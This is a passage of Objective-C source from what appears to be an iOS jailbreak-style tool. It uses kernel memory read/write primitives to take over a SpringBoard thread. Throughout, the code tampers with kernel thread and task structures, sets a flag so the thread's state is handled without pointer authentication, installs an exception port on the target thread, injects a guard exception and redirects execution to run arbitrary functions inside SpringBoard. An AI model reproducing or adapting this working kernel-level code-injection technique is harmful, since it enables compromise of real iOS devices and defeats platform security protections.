        !RCReadPointer(targetThread + o->thread_task_threads + 8,
                       &targetPrev, &operationError,
                       @"SpringBoard first-thread predecessor") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"SpringBoard first-thread ctid")) {
        goto cleanup;
    }
    uint64_t troOwner = 0, troProc = 0, troTask = 0;
    if (!RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"thread_ro owner") ||
        !RCReadPointer(targetTro + o->thread_ro_proc, &troProc,
                       &operationError, @"thread_ro proc") ||
        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"thread_ro exception actions") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"target JOP key") ||
        !RCRead64(targetThread + o->thread_options, &targetOriginalOptions,
                  &operationError, @"target original thread options") ||
        !RCRead64(targetThread + o->thread_machine_flags,
                  &targetOriginalMachineFlagsWord, &operationError,
                  @"target original machine flags") ||
        troOwner != targetThread || troProc != targetProc ||
        troTask != targetTask ||
        targetPrev != targetListHead || targetCtid == 0) {
        if (!operationError) operationError = RCError(41,
            @"SpringBoard head-thread snapshot did not match");
        goto cleanup;
    }
    BOOL originalActionPortsClear = YES;
    if (!RCExceptionActionPortsAreClear(
            originalActionsPointer, masks, o->exception_action_size,
            &originalActionPortsClear, &operationError,
            @"original target exception actions")) goto cleanup;
    if (!originalActionPortsClear &&
        !(targetOriginalMachineFlagsWord &
          RCArmMachineThreadDisableUserJOP)) {
        operationError = RCError(59,
            @"target thread had unrecognized pre-existing exception actions");
        goto cleanup;
    }
    if (!originalActionPortsClear) {
        /* A previous RemoteCall process may have exited after restoring the
         * thread but before its null-port TRO rotation completed. The
         * persistent x1 state-mode bit is the provenance marker that lets the
         * next launch safely replace that stale action through XNU. */
        inheritedStaleActions = YES;
        RCLog(logger,
            @"RC DUO HANDLER stale_action=0x%016llx provenance=no-ptrauth replacing=1",
            originalActionsPointer);
    } else if (originalActionsPointer != 0) {
        RCLog(logger,
            @"RC DUO HANDLER allocated_actions=1 selected_ports=clear");
    }
    if ((targetRopKey | targetJopKey) == 0) {
        operationError = RCError(60, @"target PAC keys were both zero");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109,
            @"target thread was already handling a Mach exception");
        goto cleanup;
    }

    // Snapshot and validate every value needed to arm the guard before the
    // TRO handoff.  After the helper returns, the slow carrier performs only
    // writes to the task/thread objects and never dereferences the captured
    // threads_ro allocation until the target is parked on our exception port.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63,
            @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    if (machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(67,
            @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TARGET pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x list=head-oldest",
        springBoardPID, targetProc, targetTask, targetThread, targetTro,
        targetCtid);

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    // Resolving each candidate costs several restored ANE reads. One live
    // candidate is enough now that the blocked helper stack uses an exact
    // retarget store rather than H18's unsigned max carrier.
    enum { RCDummyCandidateCount = 1 };
    mach_port_t candidateMach[RCDummyCandidateCount] = {0};
    uint64_t candidateThread[RCDummyCandidateCount] = {0};
    uint64_t candidateTro[RCDummyCandidateCount] = {0};
    kern_return_t kr = KERN_FAILURE;
    int selectedCandidate = -1;
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        NSError *candidateError = nil;
        kr = thread_create(mach_task_self(), &candidateMach[candidate]);
        BOOL resolved = kr == KERN_SUCCESS &&
            RCResolvePortKobject(selfTask, candidateMach[candidate],
                                 &candidateThread[candidate],
                                 &candidateError) &&
            RCReadPointer(candidateThread[candidate] + o->thread_t_tro,
                          &candidateTro[candidate],
                          &candidateError, @"dummy thread_ro");
        if (resolved) {
            selectedCandidate = (int)candidate;
            break;
        }
        if (!resolved && candidateError) operationError = candidateError;
    }
    if (selectedCandidate >= 0) {
        dummyThreadMach = candidateMach[selectedCandidate];
        dummyThread = candidateThread[selectedCandidate];
        dummyTro = candidateTro[selectedCandidate];
        RCLog(logger,
            @"RC DUO DUMMY candidate=%d/%d tro=0x%016llx target=0x%016llx ordering=exact-no-order",
            selectedCandidate + 1, RCDummyCandidateCount, dummyTro, targetTro);
    }
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        if ((int)candidate == selectedCandidate ||
            !MACH_PORT_VALID(candidateMach[candidate])) continue;
        thread_terminate(candidateMach[candidate]);
        mach_port_deallocate(mach_task_self(), candidateMach[candidate]);
    }
    if (!MACH_PORT_VALID(dummyThreadMach)) {
        if (!operationError) operationError = RCError(42,
            @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    intptr_t getpidSlide = 0;
    if (!RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        getpidSlide < 0 || (uint64_t)getpidSlide > UINT32_MAX ||
        (uint32_t)getpidSlide != selfSharedCacheSlide) {
        operationError = RCError(45, [NSString stringWithFormat:
            @"local shared-cache slide mismatch: dyld=0x%llx task=0x%x",
            (uint64_t)getpidSlide, selfSharedCacheSlide]);
        goto cleanup;
    }
    if (localPacAvailable) {
        if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                                &pacSigner, &operationError)) {
            goto cleanup;
        }
    } else {
        RCInitializePACSigner(&pacSigner);
        RCLog(logger,
            @"RC DUO PAC cooperative signer skipped (local PACIA unavailable; NO_PTRAUTH conversion path)");
    }
    pacSigner.localSharedCacheSlide = selfSharedCacheSlide;
    pacSigner.targetSharedCacheSlide = targetSharedCacheSlide;
    uint64_t targetGetpid = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            &pacSigner, (uint64_t)(uintptr_t)getpidSymbol, YES,
            &targetGetpid, &operationError, @"getpid")) goto cleanup;
    RCLog(logger,
          @"RC DUO PAC prepared thread=0x%016llx cooperative=1 self_slide=0x%08x target_slide=0x%08x target_getpid=0x%016llx",
          pacSigner.kernelThread, selfSharedCacheSlide,
          targetSharedCacheSlide, targetGetpid);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-worker-getpid-preflight"]) {
        uint64_t signedPC = 0, signedLR = 0;
        if (!RCExecutePACSigner(&pacSigner,
                targetGetpid,
                UINT64_C(0x7481000000000000),
                UINT64_C(0x401), UINT64_C(0x77d3000000000000),
                &signedPC, &signedLR, &operationError)) goto cleanup;
        RCLog(logger,
              @"RC DUO TARGET_PREFLIGHT pass=1 signed_pc=0x%016llx signed_lr=0x%016llx springboard_mutated=0",
              signedPC, signedLR);
        success = YES;
        goto cleanup;
    }

    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(
            targetThread, targetOriginalMachineFlagsWord,
            logger, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;

    // Cyanide clears MP_FATAL/MP_CORPSE before it arms any thread, so this is
    // intentionally an exact (potentially decreasing) update. Preserve the
    // neighboring task field and mutate SpringBoard only after the signer,
    // dummy thread, and exception port are all prepared.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError,
                  @"task_exc_guard delivery readback") ||
        guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66,
            [NSString stringWithFormat:
                @"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx",
                guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO GUARD address=0x%016llx original=0x%016llx deliver=0x%016llx",
        guardWordAddress, originalGuardWord, deliverGuardWord);

    // Prepare and verify every target-thread field before the TRO swap.  Once
    // exception actions are installed the old threads_ro allocation may be
    // retired, so no slow read is allowed between helper completion and AST.
    if (!RCWriteMonotonicMax64(machInfoAddress, machInfo, &operationError,
                   @"thread mach_exc guard type")) goto cleanup;
    guardFieldsPatched = YES;
    if (!RCWriteMonotonicMax64(codeAddress, guardCode, &operationError,
                   @"thread mach_exc guard code")) goto cleanup;
    uint64_t armedMachInfo = 0, armedCode = 0;
    if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError,
                  @"thread mach_exc guard type readback") ||
        !RCRead64(codeAddress, &armedCode, &operationError,
                  @"thread mach_exc guard code readback") ||
        armedMachInfo != machInfo || armedCode != guardCode) {
        if (!operationError) operationError = RCError(64,
            [NSString stringWithFormat:
                @"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
                armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO INJECT fields_ready=1 info=0x%016llx code=0x%016llx",
        armedMachInfo, armedCode);

    if (!RCReadSessionEnd(&operationError,
                          @"remote-call discovery")) goto cleanup;
    readSessionOpen = NO;

    // In particular, drain the model that read targetTro+exc_actions before
    // thread_set_exception_ports can retire that threads_ro allocation.
    if (!RCQuiesceTransport(180000, logger, &operationError, @"pre-tro")) {
        goto cleanup;
    }

    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = { machInfoAddress, codeAddress },
        .restoreValue = { originalMachInfo, originalCode },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread,
            targetTro,
            targetCtid,
            dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, NULL,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker issues AST_GUARD only after the exception action is live;
    // the validated exception message is the authoritative completion proof.
    injectionPatched = YES;
    RCLog(logger, @"RC DUO INJECT ast=0x%x code=0x%016llx state=issued",
          RCASTGuard, guardCode);

    if (!RCWaitException(exceptionPort, &firstException, 10000,
                         &operationError, @"SpringBoard EXC_GUARD")) {
        goto cleanup;
    }
    firstExceptionReceived = YES;
    if (!RCExceptionIsInjectedGuard(&firstException, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:
            @"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx",
            firstException.exception,
            firstException.codeCount ? firstException.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(gRCDuoWorkerIO,
                                  &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    RCLog(logger,
        @"RC DUO TRAP exception=%u pc=0x%016llx lr=0x%016llx sp=0x%016llx flags=0x%x",
        firstException.exception, firstException.state.pc,
        firstException.state.lr, firstException.state.sp,
        firstException.state.flags);
    if (!targetNoPtrauthEnabled ||
        !(firstException.state.flags & RCArmThreadState64NoPtrauth) ||
        !firstException.state.pc ||
        firstException.state.pc > kDuoUserVAMask ||
        !firstException.state.sp ||
        firstException.state.sp > kDuoUserVAMask) {
        operationError = RCError(168, [NSString stringWithFormat:
            @"target did not deliver canonical NO_PTRAUTH state: pc=0x%016llx sp=0x%016llx flags=0x%x",
            firstException.state.pc, firstException.state.sp,
            firstException.state.flags]);
        goto cleanup;
    }

    RCDuoThreadState callState = firstException.state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauthDispatch =
        (callState.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauthDispatch) {
        signedPC = targetGetpid;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(
                &pacSigner, targetGetpid, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR,
                &operationError)) goto cleanup;
    }
    callState.flags &= ~(RCArmThreadState64IBSignedLR |
                         RCArmThreadState64KernelSignedPC |
                         RCArmThreadState64KernelSignedLR);
    callState.pc = signedPC;
    callState.lr = signedLR;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"dispatch", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO DISPATCH mode=%@ pc=0x%016llx lr=0x%016llx post_trap_krw=options-clear",
          noPtrauthDispatch ? @"no-ptrauth" : @"signed",
          signedPC, signedLR);
    memset(callState.x, 0, 8 * sizeof(callState.x[0]));
    if (!RCReplyException(&firstException, &callState, &operationError,
                          @"SpringBoard getpid")) goto cleanup;
    firstExceptionReplied = YES;

    // Once execution has been dispatched, this port must remain actively
    // serviced until the target parks at the return sentinel.
    if (!RCWaitException(exceptionPort, &returnException,
                         MACH_MSG_TIMEOUT_NONE,
                         &operationError, @"SpringBoard getpid return")) {
        goto cleanup;
    }
    returnExceptionReceived = YES;
    pid_t observedPID = (pid_t)returnException.state.x[0];
    BOOL validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
        returnException.codeCount >= 2 && returnException.code[1] == 0x401;
    RCLog(logger,
        @"RC DUO RETURN exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx x0=0x%016llx valid=%d",
        returnException.exception,
        returnException.codeCount ? returnException.code[0] : 0,
        returnException.codeCount >= 2 ? returnException.code[1] : 0,
        returnException.state.pc, returnException.state.x[0], validReturnTrap);

    BOOL pendingActive = YES;
    BOOL overlayPassed = !runOverlay;
    RCDuoThreadState phaseOriginalState = firstException.state;
    if (runOverlay && validReturnTrap && observedPID == springBoardPID) {
        if (operation == RCDuoRemoteOperationOverlayOn ||
            operation == RCDuoRemoteOperationOverlayOff) {
            overlayPassed = RCDuoRunHUDOverlay(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive,
                operation == RCDuoRemoteOperationOverlayOn, progress,
                logger, &operationError);
        } else if (operation == RCDuoRemoteOperationHUDApply) {
            overlayPassed = RCDuoRunHUDApply(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, logger, &operationError);
        } else if (operation == RCDuoRemoteOperationGeneral) {
            overlayPassed = RCDuoGeneralSessionLoop(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, observedPID, logger,
                &operationError);
        } else {
            overlayPassed = RCDuoRunOverlay(
                &pacSigner, targetThread, targetOriginalOptions, exceptionPort,
                &returnException, &pendingActive, progress, logger,
                &operationError);
        }
    } else if (runOverlay && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid preflight returned %d, expected %d",
            observedPID, springBoardPID]);
    }
    returnExceptionReplied = !pendingActive;
    if (pendingActive) {
        returnExceptionReceived = YES;
        validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
            returnException.codeCount >= 2 &&
            returnException.code[1] == UINT64_C(0x401);
        firstException.state = phaseOriginalState;
    } else {
        returnExceptionReceived = NO;
        validReturnTrap = NO;
    }

    // A second GUARD exception means the kernel rejected the modified first
    // reply. Never send the first exception's state as the reply to that
    // different exception. A normal 0x401 return trap gets the exact original
    // NO_PTRAUTH snapshot captured after the target machine flag was enabled.
    if (!pendingActive) goto cleanup;
    RCDuoThreadState restoreState = validReturnTrap ?
        firstException.state : returnException.state;
    if (validReturnTrap &&
        (!(restoreState.flags & RCArmThreadState64NoPtrauth) ||
         !restoreState.pc || restoreState.pc > kDuoUserVAMask ||
         !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168,
            @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError,
                   @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"restore", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO RESTORE fields=exact state=%@ handler=retained",
          validReturnTrap ? @"no-ptrauth-first-exception" :
                            @"second-exception-verbatim");
    if (!RCReplyException(&returnException, &restoreState, &operationError,
                          @"SpringBoard original state")) goto cleanup;
    returnExceptionReplied = YES;

    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    RCDuoExceptionMessage repeatedException = {0};
    if (RCWaitException(exceptionPort, &repeatedException, 750, NULL,
                        @"SpringBoard restore verification")) {
        returnException = repeatedException;
        returnExceptionReceived = YES;
        returnExceptionReplied = NO;
        operationError = RCError(169, [NSString stringWithFormat:
            @"final restore was rejected: exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
            repeatedException.exception,
            repeatedException.codeCount ? repeatedException.code[0] : 0,
            repeatedException.codeCount >= 2 ? repeatedException.code[1] : 0,
            repeatedException.state.pc]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESTORE verified=1 repeat_exception=0");

    // All objects targeted by delayed models (dummy and PAC helpers included)
    // remain alive until this drain completes.  SpringBoard is already running
    // again, so an unload backlog cannot strand its oldest thread.
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;

    if (!validReturnTrap) {
        operationError = RCError(61, [NSString stringWithFormat:
            @"remote dispatch did not reach 0x401: exception=%u code0=0x%016llx code1=0x%016llx",
            returnException.exception,
            returnException.codeCount ? returnException.code[0] : 0,
            returnException.codeCount >= 2 ? returnException.code[1] : 0]);
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d",
          observedPID, springBoardPID);

    if (observedPID != springBoardPID) {
        operationError = RCError(46, [NSString stringWithFormat:
            @"remote getpid returned %d, expected %d", observedPID,
            springBoardPID]);
        goto cleanup;
    }
    if (runOverlay && !overlayPassed) {
        if (!operationError)
            operationError = RCError(167, @"Duo RemoteCall overlay failed");
        goto cleanup;
    }

    // thread_set_exception_ports replaced the target's thread_ro object when
    // it installed our action. Resolve the live replacement and run the same
    // kernel API again with a null port. This lets XNU retire the action with
    // its correct ownership and PAC state. Directly writing the captured old
    // thread_ro pointer would access freed memory.
    {
        uint64_t liveTargetTro = 0, liveDummyTro = 0;
        uint64_t liveOwner = 0, liveProc = 0, liveTask = 0;
        uint64_t liveActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro,
                           &liveTargetTro, &operationError,
                           @"live target thread_ro for handler clear") ||
            !RCReadPointer(dummyThread + o->thread_t_tro,
                           &liveDummyTro, &operationError,
                           @"live dummy thread_ro for handler clear") ||
            !RCReadPointer(liveTargetTro + o->thread_ro_owner,
                           &liveOwner, &operationError,
                           @"live thread_ro owner") ||
            !RCReadPointer(liveTargetTro + o->thread_ro_proc,
                           &liveProc, &operationError,
                           @"live thread_ro proc") ||
            !RCReadPointer(liveTargetTro + o->thread_ro_task,
                           &liveTask, &operationError,
                           @"live thread_ro task") ||
            !RCRead64(liveTargetTro + o->thread_ro_exc_actions,
                      &liveActions, &operationError,
                      @"live thread_ro exception actions") ||
            liveOwner != targetThread || liveProc != targetProc ||
            liveTask != targetTask) {
            if (!operationError) operationError = RCError(170,
                @"live target thread_ro did not match before handler clear");
            goto cleanup;
        }

        if (liveActions != 0) {
            BOOL clearMayHaveChangedActions = NO;
            BOOL clearDummyMutexSafe = YES;
            if (!RCSetExceptionPortWithTRODance(
                    selfTask, targetTask, targetThread, liveTargetTro,
                    targetCtid, dummyThreadMach, dummyThread, liveDummyTro,
                    masks, MACH_PORT_NULL,
                    EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                    ARM_THREAD_STATE64, NULL,
                    &clearMayHaveChangedActions, &clearDummyMutexSafe, NULL,
                    logger, &operationError)) {
                if (!clearDummyMutexSafe) dummyMutexSafe = NO;
                goto cleanup;
            }
            if (!clearDummyMutexSafe) {
                dummyMutexSafe = NO;
                operationError = RCError(170,
                    @"handler-clear dummy mutex was not released");
                goto cleanup;
            }
            if (!RCQuiesceTransport(180000, logger, &operationError,
                                    @"post-handler-clear")) goto cleanup;
        }

        uint64_t clearedTro = 0, clearedOwner = 0;
        uint64_t clearedProc = 0, clearedTask = 0, clearedActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro,
                           &clearedTro, &operationError,
                           @"cleared target thread_ro") ||
            !RCReadPointer(clearedTro + o->thread_ro_owner,
                           &clearedOwner, &operationError,
                           @"cleared thread_ro owner") ||
            !RCReadPointer(clearedTro + o->thread_ro_proc,
                           &clearedProc, &operationError,
                           @"cleared thread_ro proc") ||
            !RCReadPointer(clearedTro + o->thread_ro_task,
                           &clearedTask, &operationError,
                           @"cleared thread_ro task") ||
            !RCRead64(clearedTro + o->thread_ro_exc_actions,
                      &clearedActions, &operationError,
                      @"cleared thread_ro exception actions") ||
            clearedOwner != targetThread || clearedProc != targetProc ||
            clearedTask != targetTask) {
            if (!operationError) operationError = RCError(170,
                @"target thread_ro did not match after handler clear");
            goto cleanup;
        }

        BOOL clearedActionPorts = NO;
        if (!RCExceptionActionPortsAreClear(
                clearedActions, masks, o->exception_action_size,
                &clearedActionPorts, &operationError,
                @"cleared target exception actions") ||
            !clearedActionPorts) {
            if (!operationError) operationError = RCError(170,
                @"target exception-action ports did not clear through XNU");
            goto cleanup;
        }

        uint64_t restoredMachineFlags = inheritedStaleActions ?
            targetOriginalMachineFlagsWord &
                ~(uint64_t)RCArmMachineThreadDisableUserJOP :
            targetOriginalMachineFlagsWord;
        uint64_t machineFlagsReadback = 0;
        if (!RCWrite64(targetThread + o->thread_machine_flags,
                       restoredMachineFlags, &operationError,
                       @"target machine flags restore") ||
            !RCRead64(targetThread + o->thread_machine_flags,
                      &machineFlagsReadback, &operationError,
                      @"target machine flags restore readback") ||
            machineFlagsReadback != restoredMachineFlags) {
            if (!operationError) operationError = RCError(170,
                @"target machine flags did not restore");
            goto cleanup;
        }
        targetNoPtrauthEnabled = NO;
        actionsMayBeInstalled = NO;
        RCLog(logger,
            @"RC DUO HANDLER cleared=1 tro=0x%016llx actions=0x%016llx selected_ports=0 machine_flags=0x%016llx",
            clearedTro, clearedActions, restoredMachineFlags);
    }

    if (remotePID) *remotePID = observedPID;
    operationName = operation == RCDuoRemoteOperationGetPID ?
        @"getpid" : (operation == RCDuoRemoteOperationOverlayDemo ?
            @"remote-call" :
            (operation == RCDuoRemoteOperationGeneral ? @"general-session" :
             @"hud-overlay"));
    RCLog(logger,
        @"RC DUO PASS function=%@ pid=%d thread=0x%016llx restore=state,fields,task-guard,machine-flags handler=cleared",
        operationName, observedPID, targetThread);
    success = YES;

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (RCReadSessionEnd(&sessionError,
                             @"remote-call cleanup")) {
            readSessionOpen = NO;
        } else if (!operationError) {
            operationError = sessionError;
        }
    }
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->postWakeScriptSequence &&
        !postWakeRestored) {
        NSError *restoreError = nil;
        if (RCDuoWorkerIOTRORestore(gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    targetParked =
        (firstExceptionReceived && !firstExceptionReplied) ||
        (returnExceptionReceived && !returnExceptionReplied);
    // Once AST has been issued, an absent trap is not recoverable through the
    // slow carrier: the target may consume the bit while a read is in flight.
    // If a trap did arrive, the kernel-provided state below is the recovery.
    if (injectionPatched && !targetParked) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
            @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }

    if (!injectionPatched && guardFieldsPatched &&
        (targetParked || !actionsMayBeInstalled)) {
        BOOL fieldsRestored =
            RCWrite64(machInfoAddress, originalMachInfo, NULL,
                      @"cleanup mach_exc info") &&
            RCWrite64(codeAddress, originalCode, NULL,
                      @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    if (!injectionPatched && guardPatched &&
        (targetParked || !actionsMayBeInstalled) &&
        !(firstExceptionReceived && !firstExceptionReplied &&
          !returnExceptionReceived)) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }

    // A failed null-port rotation can leave the target referring to our port.
    // Keep this process, port, worker, and socket alive. Exiting would turn the
    // target action into a dead port while SpringBoard still owns it.
    if (actionsMayBeInstalled) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger,
              @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && firstExceptionReceived && !firstExceptionReplied) {
        NSError *replyError = nil;
        if (!RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-first",
                logger, &replyError) ||
            !RCReplyException(&firstException, &firstException.state,
                              &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        } else {
            firstExceptionReplied = YES;
            targetParked = NO;
        }
    }
    if (!success && returnExceptionReceived && !returnExceptionReplied) {
        NSError *replyError = nil;
        const RCDuoThreadState *failureState =
            (targetNoPtrauthEnabled && firstExceptionReceived &&
             (firstException.state.flags &
              RCArmThreadState64NoPtrauth)) ?
                &firstException.state : &returnException.state;
        if (RCPrepareCrossProcessExceptionReply(
                targetThread, targetOriginalOptions, @"failure-return",
                logger, &replyError) &&
            RCReplyException(&returnException, failureState,
                             &replyError, @"return failure restore")) {
            returnExceptionReplied = YES;
            targetParked = NO;
            RCLog(logger,
                @"RC DUO CLEANUP return_restored=%@",
                failureState == &firstException.state ?
                    @"no-ptrauth-original" : @"delivered-state");
        } else {
            RCLog(logger, @"RC DUO CLEANUP return_reply_failed=%@",
                  replyError.localizedDescription ?: @"unknown");
        }
    }
    if (!injectionPatched && guardPatched && !targetParked) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL,
                      @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger,
                  @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    if (pacSigner.optionsMarked && !targetParked) {
        if (RCWrite64(pacSigner.kernelThread + o->thread_options,
                      pacSigner.originalOptions, NULL,
                      @"cleanup PAC helper options")) {
            pacSigner.optionsMarked = NO;
        }
    }

    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!targetParked && !helperReleaseSafe &&
        (MACH_PORT_VALID(dummyThreadMach) ||
         MACH_PORT_VALID(pacSigner.thread))) {
        helperReleaseSafe = RCQuiesceTransport(
            180000, logger, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(selfThreadMach)) {
        mach_port_deallocate(mach_task_self(), selfThreadMach);
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            gRCDuoWorkerIOQuarantined = YES;
            RCLog(logger,
